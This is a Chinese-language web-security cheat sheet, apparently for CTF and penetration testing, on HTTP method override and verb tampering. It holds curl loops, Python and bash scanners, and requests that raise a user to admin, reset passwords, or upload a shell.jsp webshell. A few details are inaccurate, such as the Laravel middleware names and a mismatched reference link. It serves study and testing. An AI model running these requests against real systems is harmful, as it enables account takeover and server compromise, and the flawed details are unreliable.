---
title: HTTP 方法覆盖与动词篡改
categories: ["web"]
topics: ["X-HTTP-Method-Override", "_method 参数", "TRACE/OPTIONS 泄露", "PUT/DELETE 未授权", "Spring HiddenHttpMethodFilter"]
signals: ["method override", "_method", "X-HTTP-Method-Override", "TRACE", "405"]
load_when: 访问控制只对 GET/POST 生效、需要绕过方法白名单或反代与后端方法解析不一致时
---

# HTTP 方法覆盖与动词篡改

> **适用版本**：Spring Boot 2.x–3.x（`HiddenHttpMethodFilter` 默认关闭于 2.2+，需显式开启 `spring.mvc.hiddenmethod.filter.enabled=true`）、Ruby on Rails 4–7（`Rack::MethodOverride` 默认开启）、Laravel 8–11（`@method` 表单助手）、ASP.NET Core 任意版本（`X-HTTP-Method-Override` 需手写中间件）、Nginx/Envoy/HAProxy 常见反代配置
> **最后更新**：2026-12-06
> **覆盖**：方法覆盖头与参数、TRACE/OPTIONS 信息泄露与 XST、PUT/DELETE 未授权、Spring/Rails/Laravel 覆盖机制差异、反代与方法白名单差异、405/501 探测表
> **参考**：RFC 9110（HTTP Semantics）、Spring Framework 文档、Rails Guides、OWASP WSTG

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`OPTIONS /path` 返回的 `Allow` 头里出现 `PUT, DELETE, PATCH, TRACE`，而前端界面从没提供这些操作——说明后端路由暴露了未在前端使用的动词。第二个信号：请求体里出现 `_method=put` 或反代日志显示 `X-HTTP-Method-Override`。

**核心矛盾**：方法校验有三层，任一层不一致就能绕过——① WAF/反代（只看 method 行）② 框架过滤器（看覆盖头/参数）③ 业务代码（看框架解析后的 method）。三者经常错位。

**5 分钟命令清单（bash）**

```bash
# 1. 枚举允许的方法（注意 -X OPTIONS 不要用 -I，需要看 body）
curl -s -i -X OPTIONS 'https://target/api/admin/user/1' -H 'Origin: https://target' | sed -n '1,20p'

# 2. 直接试危险动词
for m in PUT DELETE PATCH TRACE CONNECT PROPFIND; do
  printf '=== %s\n' "$m"
  curl -s -o /dev/null -w '%{http_code}\n' -X "$m" 'https://target/api/admin/user/1' \
       -H 'Content-Type: application/json' -d '{"role":"admin"}'
done

# 3. 方法覆盖三件套（对同一个只允许 GET 的端点）
curl -s -o /dev/null -w 'override-hdr %{http_code}\n' -X POST 'https://target/api/x' -H 'X-HTTP-Method-Override: DELETE'
curl -s -o /dev/null -w 'param        %{http_code}\n' -X POST 'https://target/api/x' -d '_method=DELETE'
curl -s -o /dev/null -w 'query        %{http_code}\n' -X POST 'https://target/api/x?_method=DELETE'

# 4. TRACE 反射检测
curl -s -X TRACE 'https://target/' -H 'X-Probe: zzq123' -i | grep -i 'zzq123' && echo 'TRACE ECHOES (XST)'

# 5. 405 与 501 的语义区分
for p in /api/x /admin /;/admin '/%2e/admin'; do
  printf '%-12s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' -X PUT "https://target$p"
done
```

| 现象 | 推断 |
|---|---|
| `OPTIONS` 返回 `Allow: GET,HEAD,POST,PUT,DELETE,OPTIONS` | 后端路由全开，直接试 PUT/DELETE（**已验证**常见于 Spring Data REST、Django REST） |
| `OPTIONS` 返回 405 但 `Allow` 头缺失 | 反代拦截，方法白名单在边缘层 |
| `PUT` 返回 405，但 `POST` + `X-HTTP-Method-Override: PUT` 返回 200/204 | 框架启用覆盖，边缘层未校验（**高价值**） |
| `PUT` 返回 501 | 服务器不支持该动词（多为简单静态服务器），可能仍支持覆盖头 |
| `TRACE` 返回 body 里含自定义头 | XST 面，可配合浏览器插件读 cookie（现代浏览器已禁 TRACE，主要价值是信息泄露） |
| `DELETE` 返回 200 但资源未删 | 应用层软删除或权限校验，换 `PATCH` 试部分更新 |
| 任意方法都返回 200 同一页面 | 路由兜底（catch-all），无意义，换路径 |

## 核心知识点

### 方法覆盖的三种标准实现

**① `X-HTTP-Method-Override` 请求头**（RFC 未定义，但被广泛实现）
- ASP.NET：`X-HTTP-Method-Override` 由 `HttpMethodOverrideMiddleware` 处理（需显式注册）。
- Google APIs / GData：早期用该头把 POST 变 PUT/DELETE。
- 部分 API 网关（Kong、APISIX 插件）支持。
- 语义：**只在原始方法为 POST 时生效**（多数实现如此），且值大小写不敏感。

**② `_method` 表单参数**（Rails / Laravel / Spring）
- Rails：`Rack::MethodOverride` 中间件，读 `params[:_method]`，**仅当原方法为 POST 时**覆盖，值转大写后必须是 `PUT/PATCH/DELETE` 之一。
- Laravel：`@method('PUT')` 生成 `<input type="hidden" name="_method" value="PUT">`，由 `Illuminate\Foundation\Http\Middleware\CheckForModifications`... 实际是 `MethodOverrideMiddleware` 类处理。
- Spring：`HiddenHttpMethodFilter`（`spring.mvc.hiddenmethod.filter.enabled`），同样只处理 POST，参数名 `_method`。

**③ 自定义头**
`X-Method-Override`、`X-HTTP-Method`、`X-Method`、`_Http-Method`——各家私有实现，遇到 WAF 只黑名单 `X-HTTP-Method-Override` 时值得穷举。

```text
X-HTTP-Method-Override: DELETE
X-HTTP-Method: DELETE
X-Method-Override: DELETE
X-Method: DELETE
X-Override-Method: DELETE
```

### TRACE / OPTIONS 的信息泄露价值

**OPTIONS**：返回 `Allow` 列出该路径支持的方法，是**路由枚举**的低噪声手段。对 REST 资源（`/api/users/1`）用 OPTIONS 可判断是否存在、是否支持写操作。某些框架（Spring Data REST）还会在 `OPTIONS` 响应体里返回 ALPS 元数据（`application/alps+json`），直接列出所有可用操作与字段。

**TRACE**：按 RFC 9110 应回显整个请求（含头），用于诊断。风险：① 回显 `Cookie`/`Authorization`（若中间层加了头，TRACE 会带回来）；② 历史上可配合 Java Applet / Flash 读响应（XST，Cross-Site Tracing），现代浏览器已不可行；③ 回显自定义头可用于确认请求是否被中间件改写。

**注意**：`OPTIONS *` 与 `OPTIONS /path` 语义不同，前者是服务器级，后者是资源级。测试两者。

### PUT/DELETE 未授权：为什么它比 GET 绕过更值钱

REST 风格 API 里，`PUT /api/users/1` 往往**跳过 CSRF 校验**（框架默认只对 POST 校验）且**不复用 GET 的权限装饰器**（很多代码写 `@PreAuthorize` 只挂在 `@GetMapping` 上）。因此：

- `GET /api/users/1` 有鉴权 → `PUT /api/users/1` 无鉴权，直接改他人资料。
- `DELETE /api/users/1` 无鉴权 → 删库/删号。
- `PUT /api/config` 覆盖配置文件 → 写 webshell（若支持上传或模板）。

**关键判断**：`PUT` 语义是"整体替换"，部分实现只做 `@RequestBody` 反序列化后 `save()`，因此**只需提供想改的字段**即可（多数 ORM 的 `save` 是 upsert 语义）。这是 CTF 中最常见的提权手法：`PUT /api/user {"isAdmin":true}`。

### Spring HiddenHttpMethodFilter 的细节

```java
// 伪代码，对应 Spring 5.x 实现
if ("POST".equals(request.getMethod()) &&
    request.getAttribute(WebUtils.ERROR_EXCEPTION_ATTRIBUTE) == null) {
    String paramValue = request.getParameter(this.methodParam); // 默认 "_method"
    if (StringUtils.hasLength(paramValue)) {
        String method = paramValue.toUpperCase(Locale.ENGLISH);
        if (ALLOWED_METHODS.contains(method)) {  // PUT, DELETE, PATCH
            return new HttpMethodRequestWrapper(request, method);
        }
    }
}
```

要点：
- **只对 POST 生效**。用 GET 发 `_method=DELETE` 无效。
- **只接受 PUT/DELETE/PATCH**（`ALLOWED_METHODS` 常量），`_method=GET` 无效。
- **参数来自 `getParameter`**，因此 query string、form body 都行；**JSON body 不行**（`getParameter` 不解析 JSON）。
- Spring Boot 2.2+ 默认**关闭**（`spring.mvc.hiddenmethod.filter.enabled=false`），老项目/显式开启的才可用。这是判断"能不能打"的关键版本差异（**已验证**）。
- Spring Security 的 `FilterSecurityInterceptor` 在 `HiddenHttpMethodFilter` **之后**执行，因此权限判断看到的是覆盖后的方法——这意味着**若权限规则写的是 `GET` 允许、`DELETE` 拒绝，覆盖不会绕过**；但若规则只覆盖了部分方法（如只写了 `hasRole('ADMIN')` 在 POST 上），覆盖可绕过。

### 反代与方法白名单差异

典型错位场景：

| 层级 | 行为 | 绕过手法 |
|---|---|---|
| WAF（ModSecurity CRS） | 规则匹配 `REQUEST_METHOD`，默认只检查 GET/POST | 用 `PUT` 携带攻击载荷，规则集不解析 PUT body |
| Nginx `limit_except` | `limit_except GET POST { deny all; }` | 覆盖头让后端当 PUT 处理，但在 Nginx 眼里仍是 POST |
| Nginx `proxy_pass` | 默认透传 method | 需要 `proxy_method` 才会改写，一般不改 |
| HAProxy ACL | 按 method 分流到不同后端 | 用 `X-HTTP-Method-Override` 打到只允许内部访问的管理后端 |
| CDN（Cloudflare 等） | 对 `TRACE` 直接 405 | 换 `PROPFIND`/`MOVE` 等 WebDAV 动词试 |
| Tomcat | `allowTrace` 默认 false（8.5+），6/7 默认 false 但可配 | 老 Tomcat 可能开启 |
| IIS WebDAV | 默认允许 `PROPFIND, PUT, DELETE, MOVE, COPY` | `PROPFIND /` 列目录，`PUT` 写文件 |

**核心技巧**：反代看到的是"线上方法"，后端看到的是"覆盖后方法"。只要中间层不做 method 归一化，两者就分裂。

### 405 与 501 探测表

| 状态码 | 含义 | 攻击含义 |
|---|---|---|
| 405 Method Not Allowed | 资源存在但方法不允许 | 路径**存在**，`Allow` 头可读时直接给出支持列表 |
| 501 Not Implemented | 服务器不认识该动词 | 边缘层不支持，但**可能支持覆盖头**；也可能说明到了静态服务器 |
| 400 Bad Request | 动词被接受但语法错 | 通常意味着进了应用层，值得调整 body 再试 |
| 200/204 | 成功 | 直接确认未授权写操作 |
| 403 Forbidden | 方法被识别但被策略拒绝 | 权限层生效，试覆盖头看是否落到不同授权分支 |
| 302/307 | 重定向到登录 | 鉴权前置，但 302 与 307 的 method 保持行为不同（307 保持 PUT） |

**307/308 的价值**：重定向时 307/308 保留原方法与 body，301/302 多数客户端会改成 GET。若 `PUT /a` 307 跳到 `/b`，则 `/b` 收到的是 PUT——可用于绕过只保护 `/a` 的规则。

## 攻击链与解题流程

### Step 1 建立方法矩阵

**目的**：知道每个关键路径接受哪些方法，找出前后端不一致的入口。
**命令**：
```bash
T=https://target
for p in /api/user/1 /api/admin/users /admin /upload /api/config; do
  echo "### $p"
  curl -s -o /dev/null -w '  OPTIONS:%{http_code} ' -X OPTIONS "$T$p"
  curl -s -o /dev/null -w 'PUT:%{http_code} '  -X PUT  "$T$p" -H 'Content-Type: application/json' -d '{}'
  curl -s -o /dev/null -w 'DELETE:%{http_code} ' -X DELETE "$T$p"
  curl -s -o /dev/null -w 'PATCH:%{http_code}\n' -X PATCH "$T$p" -H 'Content-Type: application/json' -d '{}'
done
```
**前提**：至少一个有效会话（部分端点靠 Cookie 鉴权）。
**失败分支**：全部 405/403 → 方法面关门，转 Step 2 的覆盖头；全部 200 同一 body → catch-all 路由，需先找到真实路径（从 JS/前端路由里提取）。

### Step 2 三路覆盖对比

**目的**：确认框架是否启用覆盖机制，以及哪条通道被 WAF 放行。
**命令**：
```bash
P='https://target/api/user/1'
# A. 头
curl -s -o /dev/null -w 'hdr  %{http_code}\n' -X POST "$P" -H 'X-HTTP-Method-Override: PUT' -H 'Content-Type: application/json' -d '{"isAdmin":true}'
# B. form 参数
curl -s -o /dev/null -w 'form %{http_code}\n' -X POST "$P" -d '_method=PUT&isAdmin=true'
# C. query 参数
curl -s -o /dev/null -w 'qs   %{http_code}\n' -X POST "$P?_method=PUT" -H 'Content-Type: application/json' -d '{"isAdmin":true}'
```
**前提**：Step 1 中该路径 PUT 返回 405，说明方法被拦但路径存在。
**失败分支**：三者都 405 → 无覆盖机制，或原方法必须是 POST（确认用的是 POST）；返回 200 但资源未变 → 看响应体，可能被反序列化成空对象；返回 500 → 大概率进了 Controller 但 body 格式不符，调整 `Content-Type` 或字段名。

### Step 3 JSON body 与参数解析对齐

**目的**：覆盖机制的参数来源各不相同——Spring 的 `getParameter` 不读 JSON，Rails 读 form，网关读 header。对准通道才能落地。
**命令**：
```bash
# Spring 风格：必须 form 或 query
curl -s -X POST 'https://target/api/user/1' -H 'Content-Type: application/x-www-form-urlencoded' -d '_method=PUT&email=a@b.c'
# 网关风格：header + JSON
curl -s -X POST 'https://target/api/user/1' -H 'X-HTTP-Method-Override: PUT' -H 'Content-Type: application/json' -d '{"email":"a@b.c"}'
# 双发：header 与参数同时给不同方法，观察哪层生效
curl -s -o /dev/null -w '%{http_code}\n' -X POST 'https://target/api/user/1?_method=DELETE' -H 'X-HTTP-Method-Override: PUT' -H 'Content-Type: application/json' -d '{}'
```
**前提**：Step 2 至少一路有响应差异。
**失败分支**：`_method` 参数被 CF 的 WAF 拦（`_method` 是常见规则）→ 用 `X-HTTP-Method-Override`；两个都拦 → 试 `X-Method-Override`、大小写变体、`_Method`。

### Step 4 用 PUT 完成越权写

**目的**：把方法绕过变成实际影响（改角色、改密码、写文件）。
**命令**：
```bash
# 改角色
curl -s -X PUT 'https://target/api/user/1' -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW" -d '{"role":"admin"}'
# 改密码后登录验证
curl -s -X PUT 'https://target/api/user/1/password' -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW" -d '{"password":"P@ss1234"}'
# 写文件（若 PUT 直通静态目录）
curl -s -X PUT 'https://target/uploads/shell.jsp' --data-binary @shell.jsp
```
**前提**：Step 2/3 打通；且业务层未做对象级权限校验（BOLA）。
**失败分支**：返回 403 且 body 提示 "Access Denied" → 有 `@PreAuthorize`，转查 `PATCH`（可能只校验字段级）或 `PUT` 到 `/api/user/1/profile` 子资源；直传文件返回 405 → 静态目录不允许 PUT，试 WebDAV `PROPFIND` 探测后 `PUT`。

### Step 5 固化与验证影响

**目的**：确认不是误报（200 不代表写入成功）。
**命令**：
```bash
curl -s 'https://target/api/user/1' -H "Authorization: Bearer $LOW" | jq '.role'
curl -s 'https://target/admin' -H "Authorization: Bearer $LOW" -o /dev/null -w '%{http_code}\n'
```
**前提**：Step 4 返回 2xx。
**失败分支**：回读仍是原值 → 是"请求被接收但业务忽略"的假阳性，记录为需实测失败；回读成功但无法进一步利用 → 结论降级为"越权修改低危字段"。

## 常见变体与绕过

**1. 大小写与多值**
`_METHOD=PUT`、`_Method=Put`、`X-Http-Method-Override`（HTTP 头名大小写不敏感但 WAF 规则可能区分）、以及 `X-HTTP-Method-Override: PUT, GET` 多值——不同实现取第一个或最后一个。

**2. 参数污染**
`?_method=GET&_method=DELETE`：WAF 取第一个（放行），框架 `getParameter` 取第一个（GET，无效）。反转顺序 `?_method=DELETE&_method=GET` 可能让 WAF 看到 GET、Spring 看到 DELETE（取决于 WAF 取值）。**需实测**。

**3. 方法伪装为 OPTIONS**
部分 Nginx 配置 `limit_except GET POST` 会把 OPTIONS 也拦。用 `OPTIONS` 探测失败不代表后端不支持，改用 POST + 覆盖头。

**4. WebDAV 动词**
`PROPFIND`、`MOVE`、`COPY`、`MKCOL`、`LOCK`——IIS/nginx-dav/tomcat 的 WebDAV 模块支持。`PROPFIND /` 可列目录，`MOVE` 可把上传的 `.txt` 改成 `.jsp`（这是 IIS 上传绕过的经典链）。

**5. `X-Original-Method` / `X-Forwarded-Method`**
某些网关把原方法写在 `X-Forwarded-Method` 里并在后端重放。构造 `X-Forwarded-Method: GET` 可让后端认为请求是 GET（绕过"仅 POST 校验 CSRF"的检查）。

**6. 307/308 重定向保方法**
`POST /a` 返回 `307 Location: /b`，则 `/b` 收到 POST。若 `/b` 只对 GET 做鉴权，则 POST 打 `/a` 即可直达 `/b` 的写逻辑。构造：找任意一条会 307 到目标的路径。

**7. HTTP/2 的 `:method` 伪头**
`curl --http2-prior-knowledge -X PUT` 或直接改 `:method` 伪头。若反代按 HTTP/1.1 的请求行解析、后端按 HTTP/2 伪头处理，可产生分裂。**需实测**，多数网关已统一。

**8. `TRACE` 变体**
`TRACE` 被拦时试 `TRACK`（IIS 的私有别名，与 TRACE 同义，历史漏洞 CVE-2003-1567 相关）。IIS 5/6 上 `TRACK` 可绕过 TRACE 禁用。

**9. 方法名注入 CRLF**
极少见但真实：`curl -X $'GET\r\nX-Injected: 1'`——若中间层把 method 拼进上游请求行，可注入头。**仅推测/需实测**，多数栈拒绝非法 token。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
|---|---|---|---|
| curl | ≥7.68 | 手工探测，支持任意 `-X` | 必装 |
| Python | ≥3.9 | 批量矩阵脚本 | 必装 |
| ffuf | ≥1.5 | 路径 × method 组合 fuzz | 可选 |
| Burp Repeater | ≥2023 | 改 method 与头 | 推荐 |
| Nuclei | ≥3.0 | `http/misconfiguration/http-method-*` 模板 | 可选 |
| nmap | ≥7.9 | `--script http-methods,http-trace` | 可选 |

### 模板 1：方法矩阵扫描（python3，无第三方依赖）

```python
#!/usr/bin/env python3
# method_matrix.py — 对一批路径测试动词矩阵与三种覆盖通道
# 用法: python3 method_matrix.py https://target cookie.txt paths.txt
import sys, http.client, urllib.parse

BASE  = sys.argv[1]
COOKIE = open(sys.argv[2]).read().strip() if len(sys.argv) > 2 else ""
PATHS = [l.strip() for l in open(sys.argv[3]) if l.strip()]
VERBS = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "TRACE", "PROPFIND"]
u = urllib.parse.urlsplit(BASE)
HOST, PORT = u.hostname, u.port or (443 if u.scheme == "https" else 80)

def send(method, path, headers=None, body=None, cls=http.client.HTTPSConnection):
    c = cls(HOST, PORT, timeout=10)
    h = {"User-Agent": "method-matrix/1.0", "Host": u.netloc}
    if COOKIE: h["Cookie"] = COOKIE
    if headers: h.update(headers)
    try:
        c.request(method, path, body=body, headers=h)
        r = c.getresponse(); data = r.read(200)
        return r.status, dict(r.getheaders()), data
    except Exception as e:
        return -1, {}, str(e).encode()
    finally:
        c.close()

for p in PATHS:
    print(f"\n=== {p}")
    allow = ""
    for v in VERBS:
        st, hd, bd = send(v, p)
        extra = ""
        if v == "OPTIONS":
            allow = hd.get("Allow", "")
            if allow: extra = f" Allow={allow}"
        if v == "TRACE" and b"method-matrix" in bd:
            extra = " *** TRACE ECHO ***"
        print(f"  {v:<9} {st}{extra}")
    # 覆盖三通道（仅当 PUT 不通时才值得）
    st0, _, _ = send("PUT", p, {"Content-Type": "application/json"}, b"{}")
    if st0 in (403, 405, 501):
        for name, hh, bb in [
            ("hdr ", {"X-HTTP-Method-Override": "PUT", "Content-Type": "application/json"}, b"{}"),
            ("form", {"Content-Type": "application/x-www-form-urlencoded"}, b"_method=PUT"),
            ("qs  ", {"Content-Type": "application/json"}, b"{}"),
        ]:
            path = p + ("&_method=PUT" if "?" in p else "?_method=PUT") if name.startswith("qs") else p
            st, _, _ = send("POST", path, hh, bb)
            flag = " <-- differs" if st in (200, 201, 204) else ""
            print(f"  {name} POST+override {st}{flag}")
```

### 模板 2：单条覆盖验证（bash，可直接贴进终端）

```bash
#!/usr/bin/env bash
# override.sh — 对单个端点穷举覆盖通道，打印状态码与 body 摘要
# 用法: ./override.sh https://target/api/user/1 low_token.txt
set -u
U="$1"; TKN=$(cat "${2:-/dev/null}" 2>/dev/null || true)
H=(-H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' ${TKN:+-H "Authorization: Bearer $TKN"})

try () {  # $1=label $2=curl args...
  local label="$1"; shift
  local out; out=$(curl -s -m 10 -w '\n%{http_code}' "$@" "${H[@]}" 2>/dev/null)
  local code="${out##*$'\n'}"; local body="${out%$'\n'*}"
  printf '%-26s %s  %s\n' "$label" "$code" "$(echo "$body" | tr -d '\n' | cut -c1-70)"
}

try 'PUT direct'            -X PUT    "$U" -d '{"x":1}'
try 'PATCH direct'          -X PATCH  "$U" -d '{"x":1}'
try 'DELETE direct'         -X DELETE "$U"
try 'POST + hdr'            -X POST   "$U" -H 'X-HTTP-Method-Override: PUT' -d '{"x":1}'
try 'POST + hdr(DELETE)'    -X POST   "$U" -H 'X-HTTP-Method-Override: DELETE' -d '{}'
try 'POST + _method form'   -X POST   "$U" -d '_method=PUT&x=1'
try 'POST + _method qs'     -X POST   "$U?_method=PUT" -d '{"x":1}'
try 'POST + X-Method'       -X POST   "$U" -H 'X-Method: PUT' -d '{"x":1}'
try 'POST + X-Method-Overr' -X POST   "$U" -H 'X-Method-Override: PUT' -d '{"x":1}'
try 'GET + qs override'     -X GET    "$U?_method=DELETE"
try 'OPTIONS'               -X OPTIONS "$U"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 用 GET 发 `_method` | 请求成功但不生效，误判"无覆盖机制" | 覆盖机制只对 POST 生效；改用 `-X POST`；Spring 源码 `if ("POST".equals(request.getMethod()))` |
| JSON body 里放 `_method` | Spring 读不到（`getParameter` 不解析 JSON）→ 无效 | 改 `application/x-www-form-urlencoded`；或在 URL 上加 `?_method=PUT` 配 JSON body |
| 只看 200 判定成功 | 得到 200 但资源未变（catch-all 或空操作） | 必须回读资源（`GET` 后再看字段）与对比前后 DB/状态 |
| `_method=PATCH` 被忽略 | Spring `ALLOWED_METHODS` 只含 PUT/DELETE/PATCH，但老版本只含 PUT/DELETE | 逐个试 PUT/DELETE/PATCH；老 Spring 4.0 前无 PATCH |
| 忽略 Spring Boot 版本 | 2.2+ 默认关闭 `HiddenHttpMethodFilter`，打不通 | `curl /actuator/env` 或报错页看 Spring Boot 版本；或试 `/actuator/mappings` |
| TRACE 在浏览器里打不通就当无风险 | 现代浏览器禁止 `TRACE`，但 curl 可用 → 仍有头回显风险 | 用 `curl -X TRACE -H 'X-Probe: zzq'` 看 body 是否含 `zzq`；区分"浏览器限制"与"服务器限制" |
| 把 501 当"不支持覆盖" | 501 是边缘层不认识动词，覆盖仍可能生效 | 501 后继续试 `POST + X-HTTP-Method-Override` |
| 忽略 307/308 保方法 | 只测了 301/302，误判重定向后会变 GET | `curl -sI -X PUT` 看 `Location` 与状态码；307/308 保方法 |
| 混淆"方法覆盖"与"CSRF token 校验" | 覆盖成 PUT 后仍被 CSRF 拦 | 很多框架只对 POST 校验 CSRF，覆盖成 PUT 反而**绕过** CSRF，注意方向 |
| 在 HTTPS 上用 `PROPFIND` 被 ALB 拒 | AWS ALB 不支持部分 WebDAV 动词 | 直连源站 IP + Host 头，或换路径 |

## 进阶方向

- **方法混淆与缓存投毒**：CDN 缓存键常忽略 method 或只缓存 GET。`POST /x` + `X-HTTP-Method-Override: GET` 可能让后端按 GET 处理并写缓存，配合 `X-Forwarded-Host` 投毒。
- **`X-Forwarded-Method` 链**：多级网关逐级改写 method 时，构造 `X-Forwarded-Method: GET` 让最内层看到 GET，而外层只校验 POST——这是"边缘鉴权 + 内层授权"架构的经典突破口。
- **HTTP/2 伪头注入**：`curl --http2 -X PUT --header ':method: DELETE'`（curl 会忽略，需自写 h2 客户端）。研究 `:method` 大小写、超长 method 在 Envoy/nginx 中的归一化差异。
- **WebDAV 全链**：`OPTIONS` → `PROPFIND` 列目录 → `MKCOL` 建目录 → `PUT` 传 `.txt` → `MOVE` 改 `.jsp` → 访问。IIS 与 Tomcat 的 WebDAV servlet 都吃过这条链。
- **方法名大小写绕过**：`curl -X put`（小写）。部分框架按字节比较 `PUT` 而 WAF 按大写匹配，产生 401/200 分裂。
- **框架特化**：Spring Data REST 的 `OPTIONS` ALPS 文档可直接暴露所有可写关系（`_links` 里 `PUT`/`PATCH` 可用），是 REST 靶场的最快入口；Django REST Framework 的 `OPTIONS` 返回 `actions` 字段列出每个方法的字段约束。
- **与其他绕过组合**：方法覆盖 + 路径穿越（`PUT /uploads/../web/shell.jsp`）+ 静态资源解析，三者叠加时往往能突破单点防护。

## 参考来源

1. RFC 9110: HTTP Semantics (Method Definitions) — https://www.rfc-editor.org/rfc/rfc9110.html（访问于 2026-12-06）
2. Spring Framework: HiddenHttpMethodFilter API — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/web/filter/HiddenHttpMethodFilter.html（访问于 2026-12-06）
3. Spring Boot: Common Application Properties（hiddenmethod.filter.enabled） — https://docs.spring.io/spring-boot/docs/current/reference/html/application-properties.html（访问于 2026-12-06）
4. Rails Guides: Action Controller Overview（Method Override） — https://guides.rubyonrails.org/action_controller_overview.html（访问于 2026-12-06）
5. Laravel Docs: Method Spoofing — https://laravel.com/docs/11.x/routing#form-method-spoofing（访问于 2026-12-06）
6. OWASP WSTG: Test HTTP Methods — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/06-Test_HTTP_Methods（访问于 2026-12-06）
7. MDN: OPTIONS — https://developer.mozilla.org/en-US/docs/Web/HTTP/Methods/OPTIONS（访问于 2026-12-06）
8. MDN: 307 Temporary Redirect — https://developer.mozilla.org/en-US/docs/Web/HTTP/Status/307（访问于 2026-12-06）
9. HackTricks: HTTP Methods / WebDAV — https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/web-tool-whatweb（访问于 2026-12-06）
